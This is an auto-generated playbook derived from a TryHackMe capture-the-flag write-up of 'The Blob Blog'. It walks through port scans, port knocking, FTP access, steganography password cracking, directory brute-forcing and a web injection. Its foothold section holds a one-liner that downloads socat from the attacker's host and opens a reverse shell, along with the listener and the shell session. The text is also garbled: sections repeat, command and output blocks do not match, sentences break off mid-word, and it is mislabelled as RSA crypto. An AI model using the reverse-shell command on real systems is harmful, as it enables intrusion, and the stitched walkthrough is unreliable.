# The Blob Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F48B8445F0B091BF`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/The-Blob-Blog/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Blob-Blog/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe The Blob Blog room, you'll learn: Enumeration, port knocking and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe The Blob Blog room, you'll learn: Enumeration, port knocking and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for The Blob Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- FTP on Port 21

## Tools

gobuster, curl, wget, socat, python, strings, file, steghide, cyberchef, ghidra

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 6.6.1p1 Ubuntu 80 | Apache httpd 2.4.7 ((Ubuntu))

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# export RHOSTS={target_ip} 
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 e728a633664e999e8ead2f1b49ec3ee8 (DSA)
| ssh-dss AAAAB3NzaC1kc3MAAACBALXivx0EdFUjWn8Hg9zVrEE0+FIVsz0Dgt27TYzwHsc2NBir/vuOaG2wuM28Yu1yY5yX8QyIT7QvvtGwpZMS9wGy0x+mjSzMVgkkUpMDp2Yholkm9NH/CDhaA8zg3HxGd8/EdnHMLWszgF58xPCjUAtL3tZK09B4w/pdM0FFAF5BAAAAFQDzhIOaKK76v9eKeZNe0ZgkHVdyWQAAAIEAirSNjm02GVhgTbV6I60sZmY9nWORouyVp+Y+K0MQF+Jvxr0QQEWFeIVNbYNW0eg06VJ0JLexGNttrT/N6LPU4KBR7zIGOshLhXV847rwkUjODCt0ZeLjUv0X8o6T4ExZi92VLBylxQmk2OMgUIyeVPVbAsDAK2N0LFWHfpLTbl0AAACARqXryFKMWJQTJ1Ta5dX4bCZ20ulsATR

### analysis: HTTP on Port 80

Adding a new hosts to /etc/hosts: Home page: A default Apache instailation page. View source page: Let's decode them! Second encoded string: We can try to use CyberChef to decode that: Found a password! First encoded string: The decoded output is an esoteric JavaScript language called "Brainfuck" We can go to an online tool to decode that: First decoded text: So it's clear that it's referring the "port knocking". To do so, we can use knock to knock port 1, 3, 5: Then use rustscan again to discov

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# echo "$RHOSTS theblobblog.thm" >> /etc/hosts

**Expected:** <!--
K1stLS0+Kys8XT4rLisrK1stPisrKys8XT4uLS0tLisrKysrKysrKy4tWy0+KysrKys8XT4tLisrKytbLT4rKzxdPisuLVstPisrKys8XT4uLS1bLT4rKysrPF0+LS4tWy0+KysrPF0+LS4tLVstLS0+KzxdPi0tLitbLS0tLT4rPF0+KysrLlstPisrKzxdPisuLVstPisrKzxdPi4tWy0tLT4rKzxdPisuLS0uLS0tLS0uWy0+KysrPF0+Li0tLS0tLS0tLS0tLS4rWy0tLS0tPis8XT4uLS1bLS0tPis8XT4uLVstLS0tPis8XT4rKy4rK1stPisrKzxdPi4rKysrKysrKysrKysuLS0tLS0tLS0tLi0tLS0uKysrKysrKysrLi0tLS0tLS0tLS0uLS1bLS0tPis8XT4tLS0uK1stLS0tPis8XT4rKysuWy0+KysrPF0+Ky4rKysrKysrKysrKysrLi0tLS0tLS0tLS0uLVstLS0+KzxdPi0uKysrK1stPisrPF0+Ky4tWy0+KysrKzxdPi4tLVstPisrKys8XT4tLi0tLS0tLS0tLisrKysrKy4tLS0tLS0tLS0uLS0tLS0tLS0uLVstLS0+KzxdPi0uWy0+KysrPF0+Ky4rKysrKysrKysrKy4rKysrKysrKysrKy4tWy0+KysrPF0+LS4rWy0tLT4rPF0+KysrLi0tLS0tLS4rWy0tLS0+KzxdPisrKy4tWy0tLT4rKzxdPisuKysrLisuLS0tLS0tLS0tLS0tLisrKysrKysrLi1bKys+LS0tPF0+Ky4rKysrK1stPisrKzxdPi4tLi1bLT4rKysrKzxdPi0uKytbLS0+KysrPF0+LlstLS0+Kys8XT4tLS4rKysrK1stPisrKzxdPi4tLS0tLS0tLS0uWy0tLT4rPF0+LS0uKysrKytbLT4rKys8XT4uKysrKysrLi0tLS5bLS0+KysrKys8XT4rKysuK1stLS0
...
HcfP8J54AK4
...
When I was a kid, my friends and I would always knock on 3 of our neighbors doors.  Always houses 1, then 3, then 5!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# knock $

### analysis: HTTP on Port 80 (command 2)

Adding a new hosts to /etc/hosts: Home page: A default Apache instailation page. View source page: Let's decode them! Second encoded string: We can try to use CyberChef to decode that: Found a password! First encoded string: The decoded output is an esoteric JavaScript language called "Brainfuck" We can go to an online tool to decode that: First decoded text: So it's clear that it's referring the "port knocking". To do so, we can use knock to knock port 1, 3, 5: Then use rustscan again to discov

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# echo 'K1stLS0+Kys8XT4rLisrK1stPisrKys8XT4uLS0tLisrKysrKysrKy4tWy0+KysrKys8XT4tLisrKytbLT4rKzxdPisuLVstPisrKys8XT4uLS1bLT4rKysrPF0+LS4tWy0+KysrPF0+LS4tLVstLS0+KzxdPi0tLitbLS0tLT4rPF0+KysrLlstPisrKzxdPisuLVstPisrKzxdPi4tWy0tLT4rKzxdPisuLS0uLS0tLS0uWy0+KysrPF0+Li0tLS0tLS0tLS0tLS4rWy0tLS0tPis8XT4uLS1bLS0tPis8XT4uLVstLS0tPis8XT4rKy4rK1stPisrKzxdPi4rKysrKysrKysrKysuLS0tLS0tLS0tLi0tLS0uKysrKysrKysrLi0tLS0tLS0tLS0uLS1bLS0tPis8XT4tLS0uK1stLS0tPis8XT4rKysuWy0+KysrPF0+Ky4rKysrKysrKysrKysrLi0tLS0tLS0tLS0uLVstLS0+KzxdPi0uKysrK1stPisrPF0+Ky4tWy0+KysrKzxdPi4tLVstPisrKys8XT4tLi0tLS0tLS0tLisrKysrKy4tLS0tLS0tLS0uLS0tLS0tLS0uLVstLS0+KzxdPi0uWy0+KysrPF0+Ky4rKysrKysrKysrKy4rKysrKysrKysrKy4tWy0+KysrPF0+LS4rWy0tLT4rPF0+KysrLi0tLS0tLS4rWy0tLS0+KzxdPisrKy4tWy0tLT4rKzxdPisuKysrLisuLS0tLS0tLS0tLS0tLisrKysrKysrLi1bKys+LS0tPF0+Ky4rKysrK1stPisrKzxdPi4tLi1bLT4rKysrKzxdPi0uKytbLS0+KysrPF0+LlstLS0+Kys8XT4tLS4rKysrK1stPisrKzxdPi4tLS0tLS0tLS0uWy0t

**Expected:** <!--
K1stLS0+Kys8XT4rLisrK1stPisrKys8XT4uLS0tLisrKysrKysrKy4tWy0+KysrKys8XT4tLisrKytbLT4rKzxdPisuLVstPisrKys8XT4uLS1bLT4rKysrPF0+LS4tWy0+KysrPF0+LS4tLVstLS0+KzxdPi0tLitbLS0tLT4rPF0+KysrLlstPisrKzxdPisuLVstPisrKzxdPi4tWy0tLT4rKzxdPisuLS0uLS0tLS0uWy0+KysrPF0+Li0tLS0tLS0tLS0tLS4rWy0tLS0tPis8XT4uLS1bLS0tPis8XT4uLVstLS0tPis8XT4rKy4rK1stPisrKzxdPi4rKysrKysrKysrKysuLS0tLS0tLS0tLi0tLS0uKysrKysrKysrLi0tLS0tLS0tLS0uLS1bLS0tPis8XT4tLS0uK1stLS0tPis8XT4rKysuWy0+KysrPF0+Ky4rKysrKysrKysrKysrLi0tLS0tLS0tLS0uLVstLS0+KzxdPi0uKysrK1stPisrPF0+Ky4tWy0+KysrKzxdPi4tLVstPisrKys8XT4tLi0tLS0tLS0tLisrKysrKy4tLS0tLS0tLS0uLS0tLS0tLS0uLVstLS0+KzxdPi0uWy0+KysrPF0+Ky4rKysrKysrKysrKy4rKysrKysrKysrKy4tWy0+KysrPF0+LS4rWy0tLT4rPF0+KysrLi0tLS0tLS4rWy0tLS0+KzxdPisrKy4tWy0tLT4rKzxdPisuKysrLisuLS0tLS0tLS0tLS0tLisrKysrKysrLi1bKys+LS0tPF0+Ky4rKysrK1stPisrKzxdPi4tLi1bLT4rKysrKzxdPi0uKytbLS0+KysrPF0+LlstLS0+Kys8XT4tLS4rKysrK1stPisrKzxdPi4tLS0tLS0tLS0uWy0tLT4rPF0+LS0uKysrKytbLT4rKys8XT4uKysrKysrLi0tLS5bLS0+KysrKys8XT4rKysuK1stLS0
...
HcfP8J54AK4
...
When I was a kid, my friends and I would always knock on 3 of our neighbors doors.  Always houses 1, then 3, then 5!
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# knock $

### analysis: FTP on Port 21

Not allow anonymous login. How about the bob user? It worked! Let's wget all his files: Let's use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Found it! cool.jpeg.out: Looks like it's a credentials zcv:{Redacted}, and a hidden directory /bobs_safe_for_stuff?

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# ftp $RHOSTS        
Connected to {target_ip}.
220 (vsFTPd 3.0.2)
Name ({target_ip}:nam): anonymous
530 Permission denied.
ftp: Login failed
ftp> ^D
221 Goodbye.

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# wget -r ftp://bob:{Redacted}@$RHOSTS
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# cd {target_ip}               
                                                                                                           
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah
total 36K
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 4 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root  220 Jul 25  2020 .bash_logout
-rw-r--r-- 1 root root 3.7K Jul 25  2020 .bashrc
-rw-r--r-- 1 root root 8.8K Jul 25  2020 examples.desktop
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ftp
-rw-r--r-- 1 root root  675 Jul 25  2020 .profile

┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah ftp/files
total 16K
drwxr-xr-x 2 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root 8.0K Jul 28  2020 cool.jpeg
...
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# stegseek --crack ftp/files/cool.jpeg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"       
[i] Original filename: "out.txt".

### analysis: FTP on Port 21 (command 2)

Not allow anonymous login. How about the bob user? It worked! Let's wget all his files: Let's use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Found it! cool.jpeg.out: Looks like it's a credentials zcv:{Redacted}, and a hidden directory /bobs_safe_for_stuff?

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# ftp $RHOSTS                                                     
Connected to {target_ip}.
220 (vsFTPd 3.0.2)
Name ({target_ip}:nam): bob
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -lah
229 Entering Extended Passive Mode (|||63302|).
150 Here comes the directory listing.
dr-xr-xr-x    3 1001     1001         4096 Jul 25  2020 .
dr-xr-xr-x    3 1001     1001         4096 Jul 25  2020 ..
-rw-r--r--    1 1001     1001          220 Jul 25  2020 .bash_logout
-rw-r--r--    1 1001     1001         3771 Jul 25  2020 .bashrc
-rw-r--r--    1 1001     1001          675 Jul 25  2020 .profile
-rw-r--r--    1 1001     1001         8980 Jul 25  2020 examples.desktop
dr-xr-xr-x    3 65534    65534        4096 Jul 25  2020 ftp

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# wget -r ftp://bob:{Redacted}@$RHOSTS
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# cd {target_ip}               
                                                                                                           
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah
total 36K
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 4 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root  220 Jul 25  2020 .bash_logout
-rw-r--r-- 1 root root 3.7K Jul 25  2020 .bashrc
-rw-r--r-- 1 root root 8.8K Jul 25  2020 examples.desktop
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ftp
-rw-r--r-- 1 root root  675 Jul 25  2020 .profile

┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah ftp/files
total 16K
drwxr-xr-x 2 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root 8.0K Jul 28  2020 cool.jpeg
...
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# stegseek --crack ftp/files/cool.jpeg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"       
[i] Original filename: "out.txt".

### analysis: FTP on Port 21 (command 3)

Not allow anonymous login. How about the bob user? It worked! Let's wget all his files: Let's use steghide to extract hidden stuff inside it: Hmm... Let's use stegseek to crack the passphrase: Found it! cool.jpeg.out: Looks like it's a credentials zcv:{Redacted}, and a hidden directory /bobs_safe_for_stuff?

Documented artifact:
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# steghide extract -sf ftp/files/cool.jpeg
Enter passphrase: 
steghide: could not extract any data with that passphrase!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# wget -r ftp://bob:{Redacted}@$RHOSTS
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# cd {target_ip}               
                                                                                                           
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah
total 36K
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 4 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root  220 Jul 25  2020 .bash_logout
-rw-r--r-- 1 root root 3.7K Jul 25  2020 .bashrc
-rw-r--r-- 1 root root 8.8K Jul 25  2020 examples.desktop
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ftp
-rw-r--r-- 1 root root  675 Jul 25  2020 .profile

┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# ls -lah ftp/files
total 16K
drwxr-xr-x 2 root root 4.0K Jan  9 05:22 .
drwxr-xr-x 3 root root 4.0K Jan  9 05:22 ..
-rw-r--r-- 1 root root 8.0K Jul 28  2020 cool.jpeg
...
┌──(root🌸siunam)-[~/…/thm/ctf/The-Blob-Blog/{target_ip}]
└─# stegseek --crack ftp/files/cool.jpeg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "{Redacted}"       
[i] Original filename: "out.txt".

### analysis: HTTP on Port 445

Home page: View source page: We've cracked that password in stegseek. /bobs_safe_for_stuff: Blog? In the meantime, I'll use gobuster to enumerate hidden directories and files: Found hidden directory: /user /user: It's a private SSH key? Let's wget it for later use:

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/index.html           (Status: 200) [Size: 11596]
/.htaccess            (Status: 403) [Size: 292]
/.                    (Status: 200) [Size: 11596]
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/user                 (Status: 200) [Size: 3401]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# curl http://theblobblog.thm:445/user
<REDACTED_PRIVATE_KEY>

### analysis: HTTP on Port 445 (command 2)

Home page: View source page: We've cracked that password in stegseek. /bobs_safe_for_stuff: Blog? In the meantime, I'll use gobuster to enumerate hidden directories and files: Found hidden directory: /user /user: It's a private SSH key? Let's wget it for later use:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# curl http://theblobblog.thm:445/bobs_safe_for_stuff   
Remember this next time bob, you need it to get into the blog! I'm taking this down tomorrow, so write it down!
- {Redacted}

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/index.html           (Status: 200) [Size: 11596]
/.htaccess            (Status: 403) [Size: 292]
/.                    (Status: 200) [Size: 11596]
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/user                 (Status: 200) [Size: 3401]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# curl http://theblobblog.thm:445/user
<REDACTED_PRIVATE_KEY>

### analysis: HTTP on Port 445 (command 3)

Home page: View source page: We've cracked that password in stegseek. /bobs_safe_for_stuff: Blog? In the meantime, I'll use gobuster to enumerate hidden directories and files: Found hidden directory: /user /user: It's a private SSH key? Let's wget it for later use:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# wget http://theblobblog.thm:445/user

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# chmod 600 user

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
/index.html           (Status: 200) [Size: 11596]
/.htaccess            (Status: 403) [Size: 292]
/.                    (Status: 200) [Size: 11596]
[...]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:445/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100 
[...]
/user                 (Status: 200) [Size: 3401]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# curl http://theblobblog.thm:445/user
<REDACTED_PRIVATE_KEY>

### analysis: HTTP on Port 8080

Home page: Nothing weird in view source page. Again, enumerate hidden directories and files via gobuster: Found directory: /blog, /login, /review, /blog1-6 /login: In here, we can try to guess the credentials, like admin:admin: Nope.

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u http://theblobblog.thm:8080/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/blog                 (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/login                (Status: 200) [Size: 546]
/review               (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog2                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog1                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog3                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog4                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog5                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]
/blog6                (Status: 302) [Size: 219] [--> http://theblobblog.thm:8080/login]

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# gobuster dir -u

### exploitation: Initial Foothold

After banging my head against the wall, I realize that the zcv:{Redacted} is a vigenere encoded text: Let's decode that with a key that we've found in the /bobs_safe_for_stuff directory: We successfully decoded that! Let's try to login as bob: Nice! /review: /blog1: /blog2: /blog3: /blog4: /blog5: /blog6: Nothing weird. In /blog, we can submit a review. Let's try it: Our input is being outputed to /review. Now, we can try to test SQL injection, XSS, CSTI/SSTI: Looks like there is no filter at al

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:443 
2023/01/09 05:56:02 socat[58349] N opening character device "/dev/pts/1" for reading and writing
2023/01/09 05:56:02 socat[58349] N listening on AF=2 0.0.0.0:443

┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:443 
2023/01/09 05:56:02 socat[58349] N opening character device "/dev/pts/1" for reading and writing
2023/01/09 05:56:02 socat[58349] N listening on AF=2 0.0.0.0:443
                                                                2023/01/09 05:57:04 socat[58349] N accepting connection from AF=2 {target_ip}:59532 on AF=2 {target_ip}:443
                                                               2023/01/09 05:57:04 socat[58349] N starting data transfer loop with FDs [5,5] and [7,7]
                                           www-data@bobloblaw-VirtualBox:~/html2$ 
www-data@bobloblaw-VirtualBox:~/html2$ export TERM=xterm-256color
www-data@bobloblaw-VirtualBox:~/html2$ stty rows 22 columns 107
www-data@bobloblaw-VirtualBox:~/html2$ whoami;hostname;id;ip a
www-data
bobloblaw-VirtualBox
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue s

### exploitation: Initial Foothold (command 2)

After banging my head against the wall, I realize that the zcv:{Redacted} is a vigenere encoded text: Let's decode that with a key that we've found in the /bobs_safe_for_stuff directory: We successfully decoded that! Let's try to login as bob: Nice! /review: /blog1: /blog2: /blog3: /blog4: /blog5: /blog6: Nothing weird. In /blog, we can submit a review. Let's try it: Our input is being outputed to /review. Now, we can try to test SQL injection, XSS, CSTI/SSTI: Looks like there is no filter at al

```bash
wget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:443 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Blob-Blog]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:443 
2023/01/09 05:56:02 socat[58349] N opening character device "/dev/pts/1" for reading and writing
2023/01/09 05:56:02 socat[58349] N listening on AF=2 0.0.0.0:443
                                                                2023/01/09 05:57:04 socat[58349] N accepting connection from AF=2 {target_ip}:59532 on AF=2 {target_ip}:443
                                                               2023/01/09 05:57:04 socat[58349] N starting data transfer loop with FDs [5,5] and [7,7]
                                           www-data@bobloblaw-VirtualBox:~/html2$ 
www-data@bobloblaw-VirtualBox:~/html2$ export TERM=xterm-256color
www-data@bobloblaw-VirtualBox:~/html2$ stty rows 22 columns 107
www-data@bobloblaw-VirtualBox:~/html2$ whoami;hostname;id;ip a
www-data
bobloblaw-VirtualBox
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue s

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/The-Blob-Blog/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Blob-Blog/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
